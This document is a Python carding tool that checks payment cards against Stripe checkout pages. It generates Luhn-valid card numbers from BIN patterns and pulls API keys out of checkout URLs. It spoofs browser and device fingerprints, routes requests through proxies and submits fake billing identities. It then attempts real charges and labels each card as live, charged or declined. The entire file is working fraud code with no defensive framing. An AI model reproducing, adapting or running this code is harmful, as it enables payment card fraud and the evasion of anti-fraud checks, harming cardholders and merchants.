import os, re, sys, time, random, json, asyncio, base64
from datetime import datetime
from urllib.parse import urlparse, unquote, quote

import aiohttp

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
]

SEC_CH_UA = [
    '"Google Chrome";v="123", "Not:A-Brand";v="8", "Chromium";v="123"',
    '"Google Chrome";v="124", "Not:A-Brand";v="8", "Chromium";v="124"',
    '"Google Chrome";v="125", "Not:A-Brand";v="8", "Chromium";v="125"',
    '"Google Chrome";v="126", "Not:A-Brand";v="8", "Chromium";v="126"',
    '"Google Chrome";v="127", "Not:A-Brand";v="8", "Chromium";v="127"',
    '"Google Chrome";v="128", "Not:A-Brand";v="8", "Chromium";v="128"',
]

PLATFORMS = ["Windows", "macOS", "Linux"]
OS_VERSIONS = {
    "Windows": ["10.0", "10.0", "10.0", "11.0"],
    "macOS": ["10_15_7", "11_0", "12_0", "13_0", "14_0"],
    "Linux": ["x86_64", "x86_64", "aarch64"],
}

def random_ua():
    ua = random.choice(USER_AGENTS)
    return ua

def random_sec_ch_ua(ua):
    for i, s in enumerate(SEC_CH_UA):
        ver = re.search(r'Chrome/(\d+)', ua)
        if ver and f'v="{ver.group(1)}"' in s:
            return s
    return random.choice(SEC_CH_UA)

def random_platform():
    return random.choice(PLATFORMS)

API_HEADERS = {
    "accept": "application/json",
    "content-type": "application/x-www-form-urlencoded",
    "origin": "https://checkout.stripe.com",
    "referer": "https://checkout.stripe.com/",
}

def _luhn_check(partial: str) -> str:
    for d in range(10):
        test = partial + str(d)
        total = 0
        rev = test[::-1]
        for i, ch in enumerate(rev):
            n = int(ch)
            if i % 2 == 1:
                n *= 2
                if n > 9: n -= 9
            total += n
        if total % 10 == 0:
            return str(d)
    return "0"

def _get_card_len(card: str) -> int:
    prefix2 = re.sub(r"\D", "", card)[:2]
    prefix3 = re.sub(r"\D", "", card)[:3]
    if prefix2 in ("34", "37"): return 15
    if prefix2 in ("30", "36", "38") or prefix3 in ("300", "305"): return 14
    return 16

def _is_amex(card: str) -> bool:
    return re.sub(r"\D", "", card)[:2] in ("34", "37")

def generate_card(bin_pattern: str) -> dict:
    parts = bin_pattern.strip().split("|")
    raw_bin = re.sub(r"[^0-9xX]", "", parts[0])
    mm_pat = parts[1].strip() if len(parts) > 1 else None
    yy_pat = parts[2].strip() if len(parts) > 2 else None
    cvv_pat = parts[3].strip() if len(parts) > 3 else None

    card = "".join(str(random.randint(0, 9)) if c in "xX" else c for c in raw_bin)
    tlen = _get_card_len(card)

    if len(card) >= tlen:
        card = card[:tlen-1]

    while len(card) < tlen - 1:
        card += str(random.randint(0, 9))

    card += _luhn_check(card)

    yr_now = datetime.now().year

    def rnd_mm(): return str(random.randint(1, 12)).zfill(2)
    def rnd_yy(): return str(yr_now + random.randint(1, 6))[-2:]
    def rnd_cvv(): return str(random.randint(0, 9999 if _is_amex(card) else 999)).zfill(4 if _is_amex(card) else 3)

    mm = rnd_mm() if not mm_pat or mm_pat.upper() in ("XX", "X", "") else str(int(mm_pat)).zfill(2)
    yy = rnd_yy() if not yy_pat or yy_pat.upper() in ("XX", "X", "") else str(int(yy_pat))[-2:]
    cvv = rnd_cvv() if not cvv_pat or cvv_pat.upper() in ("XXX", "XXXX", "RND", "RANDOM", "") else re.sub(r"[xX]", lambda _: str(random.randint(0, 9)), cvv_pat)

    yyyy = "20" + yy if len(yy) == 2 else yy
    return {"cc": card, "month": mm, "year": yy, "cvv": cvv, "full": f"{card}|{mm}|{yyyy}|{cvv}"}

def decode_pk_from_url(url: str) -> dict:
    result = {"pk": None, "cs": None, "site": None}
    cs_match = re.search(r'cs_(live|test)_[A-Za-z0-9]+', url)
    if cs_match:
        result["cs"] = cs_match.group(0)
    if '#' not in url:
        return result
    hash_part = url.split('#')[1]
    try:
        decoded_bytes = base64.b64decode(unquote(hash_part))
        xored = ''.join(chr(b ^ 5) for b in decoded_bytes)
        pk_match = re.search(r'pk_(live|test)_[A-Za-z0-9]+', xored)
        if pk_match:
            result["pk"] = pk_match.group(0)
        site_match = re.search(r'https?://[^\s\"\'\<\>]+', xored)
        if site_match:
            result["site"] = site_match.group(0)
    except:
        pass
    return result

def gen_uuid():
    return f"{random.getrandbits(32):08x}-{random.getrandbits(16):04x}-{random.getrandbits(16):04x}-{random.getrandbits(16):04x}-{random.getrandbits(48):012x}"

def parse_proxy(raw: str):
    if not raw: return None, None
    raw = raw.strip()
    if raw.startswith("http://") or raw.startswith("https://"):
        parsed = urlparse(raw)
        if parsed.username:
            auth = aiohttp.BasicAuth(login=parsed.username, password=parsed.password or "", encoding="latin1")
            clean = f"{parsed.scheme}://{parsed.hostname}:{parsed.port}"
            return clean, auth
        return raw, None
    if "@" in raw:
        creds, hostpart = raw.rsplit("@", 1)
        user, _, pw = creds.partition(":")
        auth = aiohttp.BasicAuth(login=user, password=pw, encoding="latin1")
        return f"http://{hostpart}", auth
    parts = raw.split(":")
    if len(parts) == 4:
        if parts[1].isdigit():
            h, p, u, pw = parts
        else:
            u, pw, h, p = parts
        auth = aiohttp.BasicAuth(login=u, password=pw, encoding="latin1")
        return f"http://{h}:{p}", auth
    return f"http://{raw}", None


class AsyncStripeChecker:
    def __init__(self, url: str, proxy: str = None):
        self.url = url
        self.proxy_url, self.proxy_auth = parse_proxy(proxy)
        self.pk = None
        self.cs = None
        self.merchant = "Stripe Checkout"
        self.product = "N/A"
        self.success_url = "N/A"
        self.amount_str = "N/A"
        self.currency = "USD"
        self.session = None
        self.tracking = {"muid": gen_uuid(), "sid": gen_uuid(), "guid": gen_uuid()}

    def _gen_device(self):
        platform = random_platform()
        os_ver = random.choice(OS_VERSIONS[platform])
        ua = random_ua()
        ver_match = re.search(r'Chrome/(\d+)', ua)
        chrome_ver = ver_match.group(1) if ver_match else "123"
        screens = [(1920, 1080), (1366, 768), (1536, 864), (1440, 900), (2560, 1440), (1280, 720)]
        sw, sh = random.choice(screens)
        return platform, os_ver, ua, chrome_ver, sw, sh

    def _get_headers(self, device_info=None):
        if not device_info:
            device_info = self._gen_device()
        platform, os_ver, ua, chrome_ver, sw, sh = device_info
        hdrs = API_HEADERS.copy()
        hdrs["Referer"] = self.url
        hdrs["Authorization"] = f"Bearer {self.pk}"
        hdrs["User-Agent"] = ua
        hdrs["sec-ch-ua"] = f'"Google Chrome";v="{chrome_ver}", "Not:A-Brand";v="8", "Chromium";v="{chrome_ver}"'
        hdrs["sec-ch-ua-mobile"] = "?0"
        hdrs["sec-ch-ua-platform"] = f'"{platform}"'
        ua_data = {
            "lang": "javascript",
            "browser": {
                "name": "Chrome", "version": f"{chrome_ver}.0.0.0", "major": chrome_ver,
                "userAgent": ua, "language": "en-US", "engine": "Blink"
            },
            "device": {
                "name": platform, "version": os_ver, "platform": "Win32" if platform == "Windows" else platform,
                "hardwareConcurrency": random.choice([4, 8, 12, 16]),
                "deviceMemory": random.choice([4, 8, 16, 32]),
                "screen": {"width": sw, "height": sh, "colorDepth": 24}
            },
            "publisher": "stripe",
            "version": "2020-08-27",
            "url": self.url
        }
        ua_json = json.dumps(ua_data)
        hdrs["X-Stripe-User-Agent"] = ua_json
        hdrs["X-Stripe-Client-User-Agent"] = ua_json
        return hdrs

    async def init_session(self):
        if not self.session:
            self.session = aiohttp.ClientSession(
                connector=aiohttp.TCPConnector(limit=100, ssl=False, ttl_dns_cache=300),
                timeout=aiohttp.ClientTimeout(total=25, connect=8)
            )

    async def close(self):
        if self.session and not self.session.closed:
            await self.session.close()

    async def prefetch(self) -> bool:
        await self.init_session()
        decoded = decode_pk_from_url(self.url)
        self.pk = decoded.get("pk")
        self.cs = decoded.get("cs")

        if not self.pk or not self.cs:
            try:
                async with self.session.get(self.url, proxy=self.proxy_url, proxy_auth=self.proxy_auth) as r:
                    html = await r.text()
                    if not self.cs:
                        m1 = re.search(r'cs_(live|test)_[A-Za-z0-9]+', html)
                        if m1: self.cs = m1.group(0)
                    if not self.pk:
                        m2 = re.search(r'pk_(live|test)_[A-Za-z0-9]+', html)
                        if m2: self.pk = m2.group(0)
            except:
                pass

        if not self.cs:
            return False
        if not self.pk:
            return False

        body = f"key={self.pk}&eid=NA&browser_locale=en-US&redirect_type=url"
        prefetch_device = self._gen_device()
        try:
            async with self.session.post(
                f"https://api.stripe.com/v1/payment_pages/{self.cs}/init",
                headers=self._get_headers(prefetch_device), data=body, proxy=self.proxy_url, proxy_auth=self.proxy_auth
            ) as r:
                init_data = await r.json()
        except:
            return False

        if "error" in init_data:
            return False

        acc = init_data.get("account_settings", {})
        self.merchant = acc.get("display_name") or acc.get("business_name") or "Stripe Checkout"

        lig = init_data.get("line_item_group")
        inv = init_data.get("invoice")

        if lig:
            self.product = lig.get("description") or lig.get("product_name") or "N/A"
        elif inv:
            self.product = inv.get("description") or "N/A"

        self.success_url = init_data.get("success_url") or init_data.get("redirect_url") or "N/A"

        amt_value = 0
        if lig:
            amt_value = lig.get("total", 0)
            self.currency = lig.get("currency", "usd").upper()
        elif inv:
            amt_value = inv.get("total", 0)
            self.currency = inv.get("currency", "usd").upper()
        else:
            pi = init_data.get("payment_intent") or {}
            amt_value = pi.get("amount", 0)
            self.currency = pi.get("currency", "usd").upper()

        if amt_value > 0:
            if self.currency in ("JPY", "KRW", "VND", "IDR"):
                self.amount_str = f"{amt_value} {self.currency}"
            else:
                self.amount_str = f"{amt_value/100:.2f} {self.currency}"
        else:
            self.amount_str = "Trial"

        return True

    async def _get_fresh_cs(self) -> str:
        try:
            async with self.session.get(self.url, proxy=self.proxy_url, proxy_auth=self.proxy_auth, allow_redirects=True) as r:
                url_after = str(r.url)
                html = await r.text()
                m1 = re.search(r'cs_(live|test)_[A-Za-z0-9]+', url_after)
                if m1: return m1.group(0)
                m2 = re.search(r'cs_(live|test)_[A-Za-z0-9]+', html)
                if m2: return m2.group(0)
        except:
            pass
        return self.cs

    async def charge_card(self, card: dict) -> dict:
        result = {"card": card["full"], "status": "ERROR", "message": "Unknown error"}
        device_info = self._gen_device()
        names = ["John Smith", "James Wilson", "Robert Johnson", "Michael Brown", "David Jones",
                 "William Davis", "Joseph Miller", "Thomas Moore", "Chris Taylor", "Daniel Anderson"]
        streets = ["476 West White Mountain Blvd", "742 Evergreen Terrace", "123 Main St",
                   "456 Oak Avenue", "789 Maple Drive", "321 Elm Street", "654 Pine Road",
                   "987 Cedar Lane", "147 Birch Way", "258 Willow Court"]
        cities = ["Pinetop", "Springfield", "Portland", "Seattle", "Denver", "Phoenix", "Austin", "Miami", "Boston", "Chicago"]
        states = ["AZ", "IL", "OR", "WA", "CO", "TX", "FL", "MA", "NY", "CA"]
        zips = ["85929", "62701", "97201", "98101", "80201", "85001", "73301", "02101", "10001", "90001"]
        idx = random.randint(0, 9)
        name = random.choice(names)
        domains = ["gmail.com", "yahoo.com", "outlook.com", "hotmail.com", "aol.com", "protonmail.com", "icloud.com", "mail.com"]
        email = f"{name.lower().replace(' ', '_')}{random.randint(10, 999)}@{random.choice(domains)}"
        line1 = random.choice(streets)
        city = random.choice(cities)
        state = random.choice(states)
        zip_code = random.choice(zips)
        country = "US"
        try:
            cs_to_use = self.cs
            if "cs_live_" not in self.url and "cs_test_" not in self.url:
                fresh_cs = await self._get_fresh_cs()
                if fresh_cs:
                    cs_to_use = fresh_cs

            stripe_js_id = gen_uuid()
            elements_session_id = f"elements_session_{gen_uuid().replace('-','')[:11]}"
            client_session_id = gen_uuid()

            init_body = (
                f"key={self.pk}&eid=NA&browser_locale=en-US&redirect_type=url"
                f"&elements_session_client[stripe_js_id]={stripe_js_id}"
                f"&elements_session_client[locale]=en"
                f"&elements_session_client[referrer_host]={quote(urlparse(self.url).hostname or 'checkout.stripe.com')}"
                f"&elements_session_client[is_aggregation_expected]=false"
                f"&elements_session_client[elements_init_source]=custom_checkout"
            )
            async with self.session.post(
                f"https://api.stripe.com/v1/payment_pages/{cs_to_use}/init",
                headers=self._get_headers(device_info), data=init_body, proxy=self.proxy_url, proxy_auth=self.proxy_auth
            ) as r:
                init_data = await r.json()

            if "error" in init_data:
                result["status"] = "DECLINED"
                result["message"] = init_data["error"].get("message", "Init failed")
                return result

            checksum = init_data.get("init_checksum", "")

            lig = init_data.get("line_item_group")
            inv = init_data.get("invoice")
            if lig:
                total, subtotal = lig.get("total", 0), lig.get("subtotal", 0)
            elif inv:
                total, subtotal = inv.get("total", 0), inv.get("subtotal", 0)
            else:
                pi = init_data.get("payment_intent") or {}
                total = subtotal = pi.get("amount", 0)

            self.session.cookie_jar.update_cookies({
                "__stripe_mid": self.tracking["muid"],
                "__stripe_sid": self.tracking["sid"]
            })

            pm_body = (
                f"type=card&card[number]={card['cc']}&card[cvc]={card['cvv']}"
                f"&card[exp_month]={card['month']}&card[exp_year]={card['year'][-2:]}"
                f"&billing_details[name]={quote(name)}&billing_details[email]={quote(email)}"
                f"&billing_details[address][country]={country}&billing_details[address][line1]={quote(line1)}"
                f"&billing_details[address][city]={quote(city)}&billing_details[address][postal_code]={zip_code}"
                f"&billing_details[address][state]={state}&key={self.pk}"
                f"&muid={self.tracking['muid']}&sid={self.tracking['sid']}&guid={self.tracking['guid']}"
                f"&payment_user_agent={quote(random.choice(['stripe.js/f5e714652c; stripe-js-v3/f5e714652c; checkout', 'stripe.js/f5e714652c; stripe-js-v3/f5e714652c; payment', 'stripe.js/f5e714652c; stripe-js-v3/f5e714652c']))}"
                f"&time_on_page={random.randint(15000, 65000)}"
                f"&pasted_fields={quote(random.choice(['number', 'cvc']))}"
            )
            pm_body += (
                f"&client_attribution_metadata[client_session_id]={client_session_id}"
                f"&client_attribution_metadata[merchant_integration_source]=elements"
                f"&client_attribution_metadata[merchant_integration_subtype]=payment-element"
                f"&client_attribution_metadata[payment_intent_creation_flow]=deferred"
                f"&client_attribution_metadata[payment_method_selection_flow]=automatic"
            )

            async with self.session.post("https://api.stripe.com/v1/payment_methods", headers=self._get_headers(device_info), data=pm_body, proxy=self.proxy_url, proxy_auth=self.proxy_auth) as r:
                pm = await r.json()

            if "error" in pm:
                result["status"] = "DECLINED"
                result["message"] = pm["error"].get("message", "Card tokenization error")
                return result

            pm_id = pm.get("id")
            if not pm_id:
                result["status"] = "ERROR"
                result["message"] = "No Payment Method returned"
                return result

            conf_body = (
                f"eid=NA&payment_method={pm_id}&expected_amount={total}"
                f"&last_displayed_line_item_group_details[subtotal]={subtotal}"
                f"&last_displayed_line_item_group_details[total_exclusive_tax]=0"
                f"&last_displayed_line_item_group_details[total_inclusive_tax]=0"
                f"&last_displayed_line_item_group_details[total_discount_amount]=0"
                f"&last_displayed_line_item_group_details[shipping_rate_amount]=0"
                f"&expected_payment_method_type=card&key={self.pk}&init_checksum={quote(checksum)}"
                f"&muid={self.tracking['muid']}&sid={self.tracking['sid']}&guid={self.tracking['guid']}"
            )
            conf_body += (
                f"&version=fed52f3bc6"
                f"&client_attribution_metadata[client_session_id]={client_session_id}"
                f"&client_attribution_metadata[merchant_integration_source]=elements"
                f"&client_attribution_metadata[merchant_integration_subtype]=payment-element"
                f"&client_attribution_metadata[payment_intent_creation_flow]=deferred"
                f"&client_attribution_metadata[payment_method_selection_flow]=automatic"
                f"&elements_session_client[session_id]={elements_session_id}"
                f"&elements_session_client[locale]=en"
                f"&elements_session_client[referrer_host]={quote(urlparse(self.url).hostname or 'checkout.stripe.com')}"
                f"&elements_session_client[is_aggregation_expected]=false"
            )

            async with self.session.post(f"https://api.stripe.com/v1/payment_pages/{cs_to_use}/confirm", headers=self._get_headers(device_info), data=conf_body, proxy=self.proxy_url, proxy_auth=self.proxy_auth) as r:
                conf = await r.json()

            if "error" in conf:
                err = conf["error"]
                dc = err.get("decline_code", "")
                msg = err.get("message", "Failed")

                if "captcha" in msg.lower() or err.get("code") == "captcha_required":
                    result["status"] = "HCAPTCHA"
                    result["message"] = "Hcaptcha Required"
                elif dc == "challenge_required" or err.get("code") == "challenge_required" or dc == "require_action" or err.get("code") == "require_action":
                    result["status"] = "3DS"
                    result["message"] = "requires_action"
                elif dc in ("incorrect_cvc", "insufficient_funds", "incorrect_cvv") or \
                     any(x in msg.lower() for x in ["security code is incorrect", "insufficient funds", "cvc is incorrect", "cvv is incorrect", "incorrect cvv"]):
                    result["status"] = "LIVE"
                    result["message"] = f"{dc}: {msg}" if dc else msg
                else:
                    result["status"] = "DECLINED"
                    result["message"] = f"{dc}: {msg}" if dc else msg
            else:
                pi = conf.get("payment_intent") or {}
                st = pi.get("status", "") or conf.get("status", "")

                if st == "succeeded":
                    result["status"] = "CHARGED"
                    result["message"] = "Payment successful"
                elif st == "requires_action":
                    result["status"] = "3DS"
                    result["message"] = "requires_action"
                elif st == "requires_payment_method":
                    err_pi = pi.get("last_payment_error") or {}
                    code = err_pi.get("decline_code", "")
                    msg = err_pi.get("message", "Card declined")

                    if "captcha" in msg.lower() or code == "captcha_required":
                        result["status"] = "HCAPTCHA"
                        result["message"] = "Hcaptcha Required"
                    elif code in ("incorrect_cvc", "insufficient_funds", "incorrect_cvv") or \
                         any(x in msg.lower() for x in ["security code is incorrect", "insufficient funds", "cvc is incorrect", "cvv is incorrect", "incorrect cvv"]):
                        result["status"] = "LIVE"
                        result["message"] = f"{code} - {msg}"
                    else:
                        result["status"] = "DECLINED"
                        result["message"] = f"{code} - {msg}"
                else:
                    result["status"] = "ERROR"
                    result["message"] = f"Unknown status: {st}"

        except Exception as e:
            result["status"] = "ERROR"
            result["message"] = str(e)[:60]

        return result


async def check_stripe(url: str, cc_full: str, proxy: str = None) -> dict:
    """Check a single card (cc|mm|yyyy|cvv) against a Stripe checkout URL."""
    parts = re.split(r'[|\s]+', cc_full.strip())
    if len(parts) < 4:
        return {"card": cc_full, "status": "ERROR", "message": "Invalid card format"}
    card_data = {
        "cc": parts[0], "month": parts[1].zfill(2),
        "year": parts[2][-2:] if len(parts[2]) > 2 else parts[2],
        "cvv": parts[3], "full": cc_full.replace(" ", "|")
    }
    checker = AsyncStripeChecker(url, proxy)
    try:
        await checker.init_session()
        if not await checker.prefetch():
            return {"card": card_data["full"], "status": "ERROR", "message": "Failed to init checkout", "merchant": "N/A", "product": "N/A", "amount": "N/A", "success_url": "N/A"}
        result = await checker.charge_card(card_data)
        result["merchant"] = checker.merchant
        result["product"] = checker.product
        result["amount"] = checker.amount_str
        result["success_url"] = checker.success_url
        return result
    finally:
        await checker.close()


async def check_stripe_bin(url: str, bin_pattern: str, proxy: str = None, count: int = 1) -> list:
    """Generate cards from BIN and check against a Stripe checkout URL."""
    cards = [generate_card(bin_pattern) for _ in range(count)]
    checker = AsyncStripeChecker(url, proxy)
    try:
        await checker.init_session()
        if not await checker.prefetch():
            return [{"card": c["full"], "status": "ERROR", "message": "Failed to init checkout", "merchant": "N/A", "product": "N/A", "amount": "N/A", "success_url": "N/A"} for c in cards]
        res = []
        for c in cards:
            r = await checker.charge_card(c)
            r["merchant"] = checker.merchant
            r["product"] = checker.product
            r["amount"] = checker.amount_str
            r["success_url"] = checker.success_url
            res.append(r)
        return res
    finally:
        await checker.close()
